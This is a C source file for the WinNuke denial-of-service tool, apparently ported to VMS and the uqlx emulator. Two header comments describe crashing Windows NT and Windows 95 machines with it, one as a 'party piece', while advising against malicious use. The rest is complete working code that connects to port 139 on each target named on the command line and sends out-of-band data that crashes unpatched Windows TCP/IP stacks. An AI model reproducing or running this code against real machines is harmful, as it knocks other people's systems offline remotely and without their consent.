/*-------------------------------------------------------------------------.
| I think reality may have hit home quite hard since the release of the    |
| winnuke program on the net a few days ago. For those who haven't yet     |
| heard it's a few lines of C which will allow you to crash any Windows    |
| machine running an IP stack from anywhere on the Internet. It's really   |
| quite spectacular. I downloaded and compiled it under VMS and it crashes |
| Windows NT machines every time. Microsoft has rushed out a patch         |
| of course but considering the simplicity of winnuke.c (basically it      |
| just sets the OUT-OF-BAND flag and transmits any old data to port 139) I |
| can't help wondering how many other fatal bugs lurk in Microsoft's IP    |
| stack alone.                                                             |
|                                                                          |
| As anyone can find it with a web search for winnuke.c I don't have any   |
| problems with posting a version which will run under VMS here. I DO NOT  |
| advise anyone to run this other than to check the vulnerabilty of        |
| machines under their own control. I want to stress that I have no        |
| connection with the authoriship of this program. I just found it         |
| with an AltaVista search.                                                |
`-------------------------------------------------------------------------*/

/*------------------------------------------------------------------------.
| jh writes ...                                                           |
|                                                                         |
| Of course, I wouldn't encourage anyone to go around nuking WIN systems, |
| and anyway, many will now be upgraded so this doesn't work anymore.     |
| Still a good uqlx-TCP/IP test.                                          |
|                                                                         |
| And absolutely spectacular. I have Linux here on 'trespassersw' and     |
| about two feet away, 'tigger' happens to be running Win'95 at the       |
| moment ... but not for long. Fire up uqlx, "ex winnuke;'tigger'". To    |
| my left I hear brief disk activity --- followed almost instantly by the |
| BSOD [Blue screen of death]. Not quiet as spectacular as an NT BSOD,    |
| but quite a party piece. Time to reboot tigger into Linux mode :-).     |
|                                                                         |
| Don't be malicious now. The victim may look as if it has survived, but  |
| really a reboot is the only safe solution. And if TCP/IP ever gets      |
| ported onto QLAY to QEMUL, "ex winnuke;'localhost'" would not be a good |
| idea.                                                                   |
`------------------------------------------------------------------------*/
  
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netdb.h>
#include <unistd.h>

#define dport 139		/* Attack port: 139 is what we want */

static int open_sock (int sock, char *target, int port)
{
    struct sockaddr_in blah;
    struct hostent *he;
    memset ((char *) &blah, '0', sizeof (blah));

    blah.sin_family = AF_INET;
    blah.sin_addr.s_addr = inet_addr (target);
    blah.sin_port = htons (port);

    if ((he = gethostbyname (target)) != NULL)
    {
	blah.sin_addr = *((struct in_addr *) he->h_addr);
    }
    else
    {
	if ((blah.sin_addr.s_addr = inet_addr (target)) == (unsigned long)-1)
	{
	    perror ("gethostbyname()");
	    return (-3);
	}
    }

    if (connect (sock, (struct sockaddr *) &blah, sizeof(blah)) == -1)
    {
	perror ("connect()");
	close (sock);
	return (-4);
    }
    printf ("Connected to [%s:%d].\n", target, port);
    return 0;
}

int main (int ac, char **av)
{
    int s;

    if (ac < 2)
    {
	printf ("Usage: %s <target> ... \n", *av);
	exit (0);
    }

    while(++av,--ac)
    {
	if ((s = socket (AF_INET, SOCK_STREAM, IPPROTO_TCP)) == -1)
	{
	    perror ("socket()");
	    exit (-1);
	}

	if(0 == open_sock (s, *av, dport))
	{
	    printf ("Sending crash... ");
	    send (s, "m$", 2, MSG_OOB);
	    printf ("Done!\n");
	}
	close (s);
    }
    return 0;
}
